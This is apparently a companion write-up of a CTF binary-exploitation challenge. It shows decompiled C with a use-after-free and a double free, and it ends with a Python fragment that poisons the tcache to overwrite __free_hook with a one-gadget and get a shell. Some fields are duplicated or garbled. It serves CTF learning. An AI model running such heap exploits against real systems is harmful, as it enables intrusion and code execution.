# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C5B9F15AFFD21AD3`
> Repository: hackthebox/business-ctf-2025
> Original path: pwn/Cyber Bankrupt/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/Cyber%20Bankrupt/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Cyber Bankrupt ​ 4th Feb 2025 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Medium ​ Classification: Official

## Concept

Cyber Bankrupt ​ 4th Feb 2025 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Medium ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Heap internals

## Tools

python, gdb, checksec

## Phases

### analysis: Disassembly

Starting with main(): As expected from the interface, there are 3 main operations: transfer_money() clear_history() view_details()

```c
00001625  int32_t main(int32_t argc, char** argv, char** envp)

00001625  {
00001636      void* fsbase;
00001636      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
0000163c      banner();
00001646      pin_check();
0000164b      int32_t i = 0;
0000164b      
00001656      while (i <= 0xd)
00001656      {
00001664          i += 1;
0000166d          int64_t choice = menu();
0000166d          
00001676          if (choice == 2)
00001695              clear_history();
00001676          else if (choice == 3)
000016a1              view_details();
0000167c          else if (choice != 1)
000016b4              error("Invalid option, exiting..\n\n");
00001682          else
00001689              transfer_money();
00001656      }
00001656      
0000165f      fail("For safety reasons you are logge…");
0000165f      /* no return */
00001625  }
```

### analysis: transfer_money()

It reads up to 0x420 bytes and and writes it to acc[idx]. The twist here is that we can only choose idx == 0.

```c
0000134a  int64_t transfer_money()

0000134a  {
00001352      void* fsbase;
00001352      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
00001366      int32_t rax_1 = check_id();
00001375      info("Enter amount you want to transfe…");
0000137f      int32_t sz = read_num();
00001387      getchar();
00001387      
00001399      if ((sz  0x420))
00001399      {
000013a2          fail("Invalid amount!\n");
000013a2          /* no return */
00001399      }
00001399      
000013cb      &acc[((int64_t)rax_1)] = malloc(((int64_t)sz));
000013d6      info("Enter receiver: ");
00001404      int32_t nbytes = read(0, &acc[((int64_t)rax_1)], ((int64_t)(sz - 1)));
00001404      
00001410      if (nbytes == 0xffffffff)
00001410      {
00001419          fail("Invalid username!");
00001419          /* no return */
00001410      }
00001410      
00001432      &acc[((int64_t)nbytes)] = 0;
0000143f      loading_bar();
0000144b      success("Transaction succeed!\n\n");
00001455      int64_t result = (canary ^ *(uint64_t*)((char*)fsbase + 0x28));
00001455      
0000145e      if (result == 0)
00001466          return result;
00001466      
00001460      __stack_chk_fail();
00001460      /* no return */
0000134a  }
```

### analysis: clear_history()

It does not null the buffer after freed, leading to UAF and there is no check if the chunk is already free, leading to double free.

```c
00001467  int64_t clear_history()

00001467  {
0000146f      void* fsbase;
0000146f      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
00001483      int32_t idx = check_id();
00001492      success("Transaction history has been wip…");
000014b2      free(&acc[((int64_t)idx)]);
000014bc      int64_t result = (canary ^ *(uint64_t*)((char*)fsbase + 0x28));
000014bc      
000014c5      if (result == 0)
000014cd          return result;
000014cd      
000014c7      __stack_chk_fail();
000014c7      /* no return */
00001467  }
```

### analysis: view_details()

It just prints out the acc[idx] which is acc[0] always.

```c
000014ce  int64_t view_details()

000014ce  {
000014d6      void* fsbase;
000014d6      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
0000150d      puts(&acc[((int64_t)check_id())]);
00001517      int64_t result = (canary ^ *(uint64_t*)((char*)fsbase + 0x28));
00001517      
00001520      if (result == 0)
00001528          return result;
00001528      
00001522      __stack_chk_fail();
00001522      /* no return */
000014ce  }
```

### analysis: Overwriting `__free_hook`

Prepare to Overwrite: A small chunk of size 0x40 is allocated, and its data is set to point to free_hook in libc. This is a critical step in tcache poisoning: redirecting future allocations to the address of free_hook. Trigger Allocation at free_hook: Another allocation of size 0x100 reserves space. A subsequent allocation writes the address libc.address + 0x4f322 into the chunk. This address is a “one-gadget”—a location in libc that, when executed, typically results in a shell. Free to Trigger

```python
transfer(0, 0x40, p64(libc.sym.__free_hook))
transfer(0, 0x100)
transfer(0, 0x100, p64(libc.address + 0x4f322))
clear(0)
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `pwn/Cyber Bankrupt/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/Cyber%20Bankrupt/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
